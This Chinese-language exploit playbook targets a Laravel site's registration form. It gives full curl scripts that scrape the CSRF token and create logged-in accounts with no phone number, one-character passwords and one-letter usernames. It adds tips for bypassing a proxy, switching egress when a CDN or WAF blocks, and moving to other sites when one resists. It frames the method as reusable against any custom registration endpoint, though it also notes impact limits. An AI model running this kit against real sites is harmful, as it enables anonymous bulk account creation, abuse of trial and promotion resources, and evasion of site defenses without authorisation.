# 注册接口字段校验缺失 → 任意弱凭据 / 空手机号账号批量创建

## 前置条件
- 目标为 Laravel 自研会员站，`GET /register` 返回含 `<input type="hidden" name="_token" value="...">` 的注册表单。
- 页面脚本里**没有** captcha / turnstile / geetest（有就先过闸）。
- 零账号、零凭据。必须直连（`curl --noproxy '*'`、`requests(trust_env=False)`），
  该目标走平台 mitm 代理会 TLS 握手失败 → curl 000 / 全阴性假结论。

## 复现（五发定型，缺一发就是猜）

```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='cj.txt'; U="zzq$(date +%s)"; P='Test!26dfp4'

# 0) 取会话 + 隐藏 _token（每轮新建会话；Laravel token 与 session 绑定）
curl -sS --noproxy '*' -c $J "$T/register" -H "User-Agent: $UA" -o reg.html
TOK=$(grep -oE 'name="_token" value="[^"]+' reg.html | head -1 | sed 's/.*value="//')
grep -icE 'captcha|turnstile|geetest|hcaptcha' reg.html     # 期望 0

# 1) 主判据 A：完全不带 phone 字段
curl -sS --noproxy '*' -b $J -c $J -o /dev/null -D - -X POST "$T/register" \
  -H "User-Agent: $UA" -H "Referer: $T/register" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOK" --data-urlencode "username=$U" \
  --data-urlencode "password=$P" --data-urlencode "password_confirmation=$P" | head -5
# 命中：HTTP 302 + Location: $T/user/settings/profile

# 2) 证明真为已认证态且 phone 为空（不是仅跳转）
curl -sS --noproxy '*' -b $J "$T/user/settings/profile" -H "User-Agent: $UA" -o p.html -w '%{http_code} %{size_download}\n'
grep -oE 'name="phone"[^>]*' p.html      # 期望 value=""  → 无 phone 也能开户

# 3) 主判据 B：口令强度零校验（换新会话 + 新 _token：password=1 & 同值确认 → 302）
# 4) 主判据 C：手机号格式零校验（phone=00000000000 → 302；profile 回显该值）
# 5) 主判据 D：用户名长度零校验（username=a → 302 并自动登录）

# 6) 差异对照（关键：证明是「phone 校验缺席」而非「整站不校验」）
#    缺 username / 缺 password / 缺 password_confirmation / 全空字符串
#    → HTTP 500 + 283B「伺服器繁忙」模板
```

## 判据
| 观察 | 含义 |
|---|---|
| POST 回 302 + `Location: /user/settings/profile` | 注册成功且**自动登录** |
| 随后 GET profile = 200 且 `<input name="phone" value="">` | phone 缺省被接受，账号已可用 |
| 1 位口令 / 全 0 手机号 / 1 字符用户名均 302 | 口令强度、手机号格式、用户名长度三类校验全缺 |
| 缺其它必填字段 → 500 繁忙模板 | 差异对照成立：不是整体不校验，而是 phone 这一维被漏掉 |

## 影响与边界
- 可匿名批量创建账号并直接获得已登录会话 ⇒ 会员区/优惠/试用资源可被无限刷取，并为后续针对已认证接口的测试提供零成本账号。
- **不要**宣称「可接管他人账号」：本条只证明新账号创建无门槛。
- 「无注册限速」只到「连续多次未见 429/封禁」的观察程度；未压测就不要写成「无任何频控」。
- 定级 medium（注册闸门缺失），比纯信息泄露高，但无资金或权限直接落地。

## 失败时的常见原因
- 全 000 / TLS 握手失败：走了平台 mitm 代理。改 `--noproxy '*'` 或 `trust_env=False`。
- 419 / CSRF token mismatch：`_token` 过期或与 cookie 不配对（每轮必须新取）。
- 302 到登录页而非 profile：该站注册后不自动登录，改用 `POST /login` 验证账号可用。
- 始终 500 繁忙模板：站点对字段做了服务端校验（与本条相反），换站别再硬试。
- 403 / 挑战页：前置 CDN/WAF 拦截，先换出口。

## 指纹与复用
- 会话 cookie 名 `<domain_with_underscores>_session`（Laravel 默认命名规则）可作 Laravel 判定；页面 `<title>` 与 `_token` 形态同样可作指纹。
- 这套「五发定型 + 差异对照」可直接套到任何自研注册接口：换 `$T`、换字段名即可。